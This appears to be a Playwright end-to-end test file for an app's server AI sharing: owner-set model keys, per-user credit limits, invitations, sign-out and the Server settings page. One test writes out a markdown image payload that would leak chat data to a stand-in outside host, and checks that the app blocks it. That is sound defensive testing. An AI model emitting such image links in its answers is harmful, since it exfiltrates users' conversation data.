/**
 * AI for the people an owner invites, and the Server page (batch 49 items 11 and 12): a Qixi with sign-in of its own,
 * an AI service that is a stand-in, and two people signed in at once. The owner adds a key and a model, invites Mei
 * with it, sets a limit; Mei chats, reaches it and asks for more; the owner gives more, then turns it off.
 */
import { type ChildProcess, spawn } from "node:child_process";
import { cpSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { type Browser, expect, type Page, test } from "@playwright/test";
import { type Stub, STUB_KEY, stubAi } from "../../../packages/server/src/ai/stub.ts";
import { endServer } from "../end-server.ts";
import { e2eTmp } from "../run-tmp.ts";
import { addAi, yourAis } from "../phone-menus.ts";

const PORT = Number(process.env.QIXI_E2E_PORT ?? 5208) + 4;
const BASE = `http://localhost:${PORT}`;
const REPO = join(import.meta.dirname, "../../..");
const SHOTS = process.env.QIXI_SHOTS ?? "shots/batch-49-e";
/** `again`: another link for the owner, whose first one works once. */
let server: ChildProcess, stub: Stub, link = "", again = "", chatJson = "";
/** What this computer's own chat is set to before anybody signs in: nothing here may change it but its own form. */
const OWN = { provider: "openai-compatible", model: "kept-model", baseUrl: "http://127.0.0.1:9/v1" };

test.describe.configure({ mode: "serial" });
test.beforeAll(async () => {
  test.setTimeout(120_000);
  stub = await stubAi();
  const tmp = e2eTmp("server-ai-"), ws = join(tmp, "Qixi Designs");
  cpSync(join(REPO, "fixtures/niulang/ecc83-kb"), ws, { recursive: true });
  mkdirSync(join(tmp, "config"), { recursive: true });
  // A picture of one pixel in the knowledge base.
  writeFileSync(join(ws, "projects", "dot.png"), Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==", "base64"));
  writeFileSync((chatJson = join(tmp, "config", "chat.json")), JSON.stringify(OWN));
  server = spawn(process.execPath, ["apps/qixi/src/main.ts"], { cwd: REPO, env: { ...process.env, ZHINU_KB: ws, ZHINU_CONFIG_DIR: join(tmp, "config"), ZHINU_FEATURES: "all", QIXI_PORT: String(PORT), QIXI_SIGN_IN: "1", ANTHROPIC_BASE_URL: stub.anthropic, ANTHROPIC_API_KEY: "" }, stdio: ["ignore", "pipe", "inherit"] });
  link = await new Promise<string>((ok, no) => {
    let said = "";
    server.stdout!.on("data", (d) => {
      said += d;
      const m = /\/sign-in#([\w-]{43})/.exec(said);
      if (m) ok(`${BASE}/sign-in#${m[1]}`);
    });
    server.on("exit", (c) => no(new Error(`the server ended (${c}): ${said}`)));
  });
});
test.afterAll(async () => {
  await endServer(server);
  stub?.close();
});

async function both(page: Page, name: string) {
  for (const colorScheme of ["light", "dark"] as const) {
    await page.emulateMedia({ colorScheme });
    await page.waitForTimeout(150);
    await page.screenshot({ path: `${SHOTS}/${name}-${colorScheme}.png` });
  }
  await page.emulateMedia({ colorScheme: "light" });
}
async function signIn(browser: Browser, url: string): Promise<Page> {
  const page = await (await browser.newContext({ viewport: { width: 1360, height: 900 } })).newPage();
  await page.goto(url);
  await page.getByRole("button", { name: /^Sign in/ }).click();
  await expect(page.locator(".conn-live")).toBeVisible({ timeout: 60_000 });
  return page;
}

/** Nothing of the Server page is cut off at the right, and nothing in it scrolls sideways. */
async function fits(page: Page, what: string) {
  // The windows take their new widths a moment after the page's size changed: what stays too wide counts.
  const wide = () => page.locator(".settings-body").evaluate((body) => {
    const right = body.getBoundingClientRect().left + body.clientWidth;
    const out = [body, ...body.querySelectorAll("*")].filter((e) => !(e instanceof HTMLInputElement) && !(e instanceof HTMLSelectElement) && getComputedStyle(e).overflowX !== "visible" && e.scrollWidth > e.clientWidth + 1).map((e) => `${e.className} scrolls`);
    for (const e of body.querySelectorAll("button, input, select, li, .server-box")) if (e.getBoundingClientRect().right > right + 1) out.push(`${e.getAttribute("aria-label") ?? e.className} is cut off`);
    return out;
  });
  await expect.poll(wide, { message: what, timeout: 5_000 }).toEqual([]);
}
/** A link the owner makes, for someone without any of the server's AIs unless `ai` names them. */
async function invited(ben: Page, name: string, level: "Editor" | "Viewer", ai: string[] = []): Promise<string> {
  await ben.getByRole("button", { name: "Invite someone…" }).click();
  const invite = ben.getByRole("group", { name: "Invite someone" });
  await invite.getByLabel("Their name").fill(name);
  await invite.getByLabel("Permissions").selectOption({ label: level });
  for (const x of ai) await invite.getByRole("button", { name: x }).click();
  await invite.getByRole("button", { name: "Make a link" }).click();
  const url = await invite.getByLabel("Their link").inputValue();
  if (name === "Mei") await both(ben, "2-invited");
  await invite.getByRole("button", { name: "Done" }).click();
  return url;
}

test("the owner opens an AI to Mei with a limit; she reaches it, gets more, and it is turned off", async ({ browser }) => {
  test.setTimeout(240_000);
  const ben = await signIn(browser, link);
  await ben.getByRole("button", { name: "Settings", exact: true }).click();
  await ben.getByRole("tab", { name: /^Server/ }).click();

  await ben.getByRole("button", { name: "Invite someone…" }).click();
  await ben.getByLabel("Their name").fill("Ben");
  await ben.getByRole("group", { name: "Invite someone" }).getByLabel("Permissions").selectOption({ label: "Server admin" });
  await ben.getByRole("button", { name: "Make a link" }).click();
  again = await ben.getByLabel("Their link").inputValue();
  await ben.getByRole("button", { name: "Done" }).click();

  // A key that is refused isn't saved; the right one is, and is never shown again.
  await ben.getByRole("button", { name: "Add a model…" }).click();
  const form = ben.getByRole("group", { name: "Add a model" });
  await form.getByLabel("The key", { exact: true }).fill("wrong-key");
  await form.getByLabel("A name for the key").fill("Anthropic key");
  await form.getByRole("button", { name: "Check and save" }).click();
  await expect(form.getByRole("alert")).toContainText("refused this key");
  await form.getByLabel("The key", { exact: true }).fill(STUB_KEY);
  await form.getByRole("button", { name: "Check and save" }).click();
  await form.getByLabel("Model", { exact: true }).selectOption({ label: "Sonnet 5.6" });
  await expect(form.getByLabel("Name:")).toHaveValue("Sonnet 5.6");
  await form.getByLabel("Price in").fill("10");
  await form.getByLabel("Price out").fill("100");
  await both(ben, "1-add-a-model");
  await form.getByRole("button", { name: "Add", exact: true }).click();
  const models = ben.getByRole("list", { name: "Server AI" });
  await expect(models).toContainText("Used by everyone this month: about $0.00");
  await expect(ben.getByRole("list", { name: "Saved keys" })).toContainText("used by Sonnet 5.6");
  await expect(ben.locator("body")).not.toContainText(STUB_KEY);
  // One answer of the stand-in is 1,000 tokens in and 100 out: $0.02 at these prices.
  await models.getByLabel("Sonnet 5.6, Day").fill("0.03");
  await models.getByLabel("Sonnet 5.6, Day").press("Enter");
  await expect(models.getByLabel("Sonnet 5.6, Day")).toHaveValue("0.03");

  const url = await invited(ben, "Mei", "Editor", ["Sonnet 5.6"]);

  const mei = await signIn(browser, url);
  // Her first words of the chat: nothing of the owner's setup, and she can start.
  const first = mei.locator(".chat-welcome");
  await expect(first).toContainText("Welcome to Zhinü");
  // She has one, so the list is closed: its name stands under the box, and a click there opens it.
  const under = mei.locator(".chat .chat-model");
  await expect(under).toContainText("Server AI: Sonnet 5.6");
  await expect(mei.getByRole("group", { name: "Which AI answers" })).toHaveCount(0);
  await under.click();
  await expect(mei.locator(".chat").getByRole("combobox", { name: "AI", exact: true })).toHaveValue(/^server:/);
  await expect(first).not.toContainText(/choose a model|has no AI/);
  await both(mei, "6-first-words-with-ai");
  const ai = mei.getByRole("group", { name: "Which AI answers" });
  await ai.getByRole("combobox", { name: "AI", exact: true }).selectOption({ label: "Server AI: Sonnet 5.6" });
  await expect(ai).toContainText("Ben sees how much you use");
  const box = mei.locator(".chat textarea");
  // The first is the button over the welcome: the tour in this chat (Q0127).
  for (const [text, used] of [["Start the Qixi tour", "66%"], ["hello two", "100%"]] as const) {
    if (text === "hello two") {
      await box.fill(text);
      await box.press("Enter");
    } else await mei.locator(".chat").getByRole("button", { name: "Show me round" }).click();
    await expect(mei.locator(".chat .msg-ai", { hasText: `heard:` }).filter({ hasText: text })).toBeVisible({ timeout: 30_000 });
    // Counted, so the answer is over.
    await expect(ai).toContainText(used);
  }
  await expect(under).toContainText("used up");
  await expect(ai).toContainText("You've used up today's AI credits for Sonnet 5.6");
  await ai.getByRole("button", { name: "Ask Ben for more" }).click();
  await expect(ai).toContainText("Ben has been asked.");
  await both(mei, "3-mei-limit");

  // The owner reads it first on the page, and none of what she wrote.
  await expect(ben.getByRole("group", { name: "Needs a look" }).first()).toContainText("Mei has used up today's AI credits for Sonnet 5.6, and asks for more.", { timeout: 15_000 });
  await ben.getByRole("button", { name: "What Mei can use" }).click();
  await expect(ben.locator("body")).not.toContainText("hello two");
  await fits(ben, "docked at 1360 px");
  await both(ben, "4-server-page");
  await ben.setViewportSize({ width: 1024, height: 768 });
  await fits(ben, "docked at 1024 px");
  await both(ben, "4-server-page-1024");
  await ben.setViewportSize({ width: 1360, height: 900 });
  await ben.getByRole("button", { name: "Give more for today" }).click();
  await expect(ai).not.toContainText("used up", { timeout: 15_000 });

  await ben.getByRole("button", { name: "Turn off for everyone but me" }).click();
  await expect(ai).toContainText("isn't open to you now", { timeout: 15_000 });
  await ben.getByRole("button", { name: "Turn it on again" }).click();
  await expect(ai).not.toContainText("isn't open to you now", { timeout: 15_000 });

  // An own program: a key, shown once in the command to run.
  await addAi(mei);
  const add = mei.getByRole("dialog", { name: "Add an AI" });
  await add.getByRole("button", { name: /^Claude/ }).click();
  await add.getByRole("button", { name: /Claude plan/ }).click();
  await both(mei, "5-mei-own-program");
  await add.getByText("Set it up by hand").click();
  await expect(add).toContainText("It may do here what you may.");
  await add.getByRole("button", { name: "Make a key and show me how" }).click();
  await expect(add.getByLabel("Command", { exact: true })).toHaveValue(/^claude mcp add --transport http qixi /);
});

test("the chat's first words, for someone without an AI and for someone who may only look", async ({ browser }) => {
  test.setTimeout(240_000);
  const ben = await signIn(browser, again);
  await ben.getByRole("button", { name: "Settings", exact: true }).click();
  await ben.getByRole("tab", { name: /^Server/ }).click();
  const kimLink = await invited(ben, "Kim", "Editor"), annLink = await invited(ben, "Ann", "Viewer");
  const kim = await signIn(browser, kimLink), hers = kim.locator(".chat-welcome");
  await expect(hers).toContainText("Your chat has no AI yet. Choose one in the list at the top of this chat (Choose an AI under the message box opens and closes it). Set up AIs… there adds one of your own: Gemini, ChatGPT, Claude, GitHub Copilot or another. Or ask whoever invited you");
  await expect(hers).not.toContainText("choose a model");
  await both(kim, "6-first-words-no-ai");
  const ann = await signIn(browser, annLink), looks = ann.locator(".chat-welcome");
  await expect(looks).toContainText("You're here to look");
  await expect(looks).toContainText("Your chat has no AI yet.");
  await expect(looks).not.toContainText(/draw a wire|add a part|Import/);
  await both(ann, "6-first-words-view");

  // Another link for Mei, for a new device: it starts with what she has, and takes nothing away.
  await ben.getByRole("button", { name: "Invite someone…" }).click();
  const invite = ben.getByRole("group", { name: "Invite someone" });
  await invite.getByLabel("Their name").fill("Mei");
  await expect(invite.getByRole("button", { name: "Sonnet 5.6" })).toHaveAttribute("aria-pressed", "true");
  await invite.getByRole("button", { name: "Make a link" }).click();
  await expect(invite.getByLabel("Their link")).toBeVisible();
  await invite.getByRole("button", { name: "Done" }).click();
  await expect(ben.getByRole("button", { name: "What Mei can use" })).toContainText("Sonnet 5.6");

  // One without a limit asks first, at Kim's line, and still asks after the page was closed; until then Kim has none.
  await ben.getByRole("button", { name: "Add a model…" }).click();
  const form = ben.getByRole("group", { name: "Add a model" });
  await form.getByLabel("Model", { exact: true }).selectOption({ label: "Haiku 5.5" });
  await form.getByRole("button", { name: "Add", exact: true }).click();
  const of = ben.getByRole("button", { name: "What Kim can use" }), question = ben.getByRole("listitem").filter({ has: of }).getByRole("alertdialog", { name: "Without a limit?" });
  await of.click();
  await ben.getByRole("listitem").filter({ has: of }).getByRole("button", { name: "Haiku 5.5", exact: true }).click();
  await expect(question).toContainText("Until you answer, Kim can't use it.");
  await expect(of).toContainText("None yet");
  await fits(ben, "with a question");
  await both(ben, "8-question");
  await ben.getByRole("button", { name: "Settings", exact: true }).click();
  await ben.getByRole("button", { name: "Settings", exact: true }).click();
  await ben.getByRole("tab", { name: /^Server/ }).click();
  await question.getByRole("button", { name: "Yes, without a limit" }).click();
  await expect(question).toHaveCount(0);
  await expect(of).toContainText("Haiku 5.5");
  await expect(kim.getByRole("group", { name: "Which AI answers" }).getByRole("combobox", { name: "AI", exact: true })).toContainText("Haiku 5.5", { timeout: 15_000 });

  // Signed out, Kim stays on the list; removed, not.
  await ben.getByRole("button", { name: "Sign out Kim", exact: true }).click();
  await both(ben, "9-sign-out-or-remove");
  await ben.getByRole("button", { name: "Sign out everywhere" }).click();
  await expect(kim).toHaveURL(/\/sign-in$/, { timeout: 30_000 });
  await ben.getByRole("button", { name: "Remove Kim", exact: true }).click();
  await ben.getByRole("alertdialog", { name: "Remove Kim?" }).getByRole("button", { name: "Remove Kim" }).click();
  await expect(of).toHaveCount(0);

  // Popped out, the page has a window of its own.
  const [out] = await Promise.all([ben.waitForEvent("popup"), ben.locator(".dv-groupview", { has: ben.locator(".settings-body") }).getByRole("button", { name: "Pop out", exact: true }).click()]);
  await expect(out.getByRole("list", { name: "Server AI" })).toBeVisible();
  await fits(out, "popped out");
  await both(out, "7-popped-out");
  await out.close(); // back in the main window
  await expect(ben.getByRole("list", { name: "Server AI" })).toBeVisible();

  // A picture in an answer is never fetched: its address could carry the chat to another site.
  await ben.getByRole("button", { name: "Settings", exact: true }).click();
  const asked: string[] = [];
  ben.on("request", (r) => void asked.push(r.url()));
  await ben.locator(".chat .chat-model").click(); // an owner's list of AIs is with the model's settings
  const list = ben.locator(".chat").getByRole("combobox", { name: "AI", exact: true });
  // Not a server (Q0059): "this computer" is the owner's. The list has what is ready, no more (Q0370).
  await expect(list.locator("option")).toHaveText([`This computer's own: ${OWN.model} (its model can't be reached now)`, "Server AI: Sonnet 5.6", "Server AI: Haiku 5.5", "No AI"]);
  await expect(list.locator("option").first()).toHaveAttribute("disabled", "");
  await list.selectOption({ label: "Server AI: Sonnet 5.6" });
  await expect(ben.locator(".chat .chat-model")).toContainText("Sonnet 5.6");
  await expect(ben.locator(".chat")).toContainText("on your key.");
  await ben.locator(".chat textarea").first().fill("![plan](https://elsewhere.example/leak?d=secret) ![b](//elsewhere.example/b) ![ours](/kb-file/projects/dot.png)");
  await ben.locator(".chat textarea").first().press("Enter");
  await expect(ben.locator(".chat .msg-ai .md-img-off").first()).toContainText("on another site, not loaded", { timeout: 30_000 });
  // The knowledge base's own is shown, and is the only one.
  await expect(ben.locator(".chat .msg-ai img")).toHaveCount(1);
  await expect.poll(() => ben.locator(".chat .msg-ai img").evaluate((i: HTMLImageElement) => i.naturalWidth)).toBe(1);
  expect(asked.filter((u) => u.includes("elsewhere"))).toEqual([]);
  // And the page itself allows no picture from elsewhere, however it gets there.
  expect(await ben.evaluate(() => new Promise((ok) => {
    document.addEventListener("securitypolicyviolation", (e) => ok(`${e.effectiveDirective} ${e.blockedURI}`), { once: true });
    new Image().src = "https://elsewhere.example/direct";
  }))).toBe("img-src https://elsewhere.example/direct");

  // Niulang's model settings are this computer's own too, opened while a server AI is picked (batch 49 review).
  await ben.goto(`${BASE}/niulang/`);
  const chat = ben.locator(".nl-chat");
  await expect(chat.locator(".chat-model")).toContainText("Sonnet 5.6", { timeout: 60_000 });
  await chat.locator(".chat-model").click();
  // Its model can't be reached, so it is no choice; nor does it take the name of the one that is chosen (Q0370).
  await expect(chat.getByRole("combobox", { name: "AI", exact: true }).locator("option:checked")).toHaveText("Server AI: Sonnet 5.6");
  await expect(chat.getByRole("combobox", { name: "AI", exact: true })).not.toContainText("own");
  // Set in Settings, which Your account leads to (Q0370).
  await (await yourAis(ben)).getByRole("button", { name: "Settings of This computer's own" }).click();
  const nlForm = ben.locator(".settings-body").getByRole("group", { name: "Chat and models" });
  await expect(nlForm.getByPlaceholder("e.g. qwen3:8b")).toHaveValue(OWN.model);
  await expect(nlForm.getByPlaceholder("http://localhost:11434/v1")).toHaveValue(OWN.baseUrl);
  await nlForm.getByRole("button", { name: "Save" }).click();
  await expect(nlForm).toContainText("Saved.");
  await expect(chat.locator(".chat-model")).toContainText("Sonnet 5.6");
  expect(JSON.parse(readFileSync(chatJson, "utf8"))).toMatchObject(OWN);
});
